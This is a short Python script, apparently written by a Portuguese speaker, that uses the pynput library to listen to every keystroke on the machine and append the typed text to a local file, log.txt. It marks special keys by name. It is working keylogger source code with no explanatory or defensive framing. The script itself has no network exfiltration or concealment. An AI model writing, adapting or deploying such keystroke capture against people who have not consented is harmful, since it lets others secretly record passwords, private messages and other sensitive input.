from pynput import keyboard

IGNORAR = {
    keyboard.Key.shift,
    keyboard.Key.ctrl,
    keyboard.Key.alt,
    keyboard.Key.cmd,
    keyboard.Key.shift_r,
    keyboard.Key.shift_l,
    keyboard.Key.ctrl_l,
    keyboard.Key.ctrl_r,
    keyboard.Key.alt_l,
    keyboard.Key.alt_r,
    keyboard.Key.caps_lock
}

def on_press(key):
    with open("log.txt", "a", encoding="utf-8") as f:
        try:
            # Ignora caracteres de controlo (ex: Ctrl+C, Ctrl+V)
            if key.char and key.char.isprintable():
                f.write(key.char)
        except AttributeError:
            if key == keyboard.Key.space:
                f.write(" ")
            elif key == keyboard.Key.enter:
                f.write("\n")
            elif key == keyboard.Key.tab:
                f.write("\t")
            elif key == keyboard.Key.backspace:
                f.write(" ")
            elif key not in IGNORAR:
                f.write(f" [{key.name}] ")

with keyboard.Listener(on_press=on_press) as listener:
    listener.join()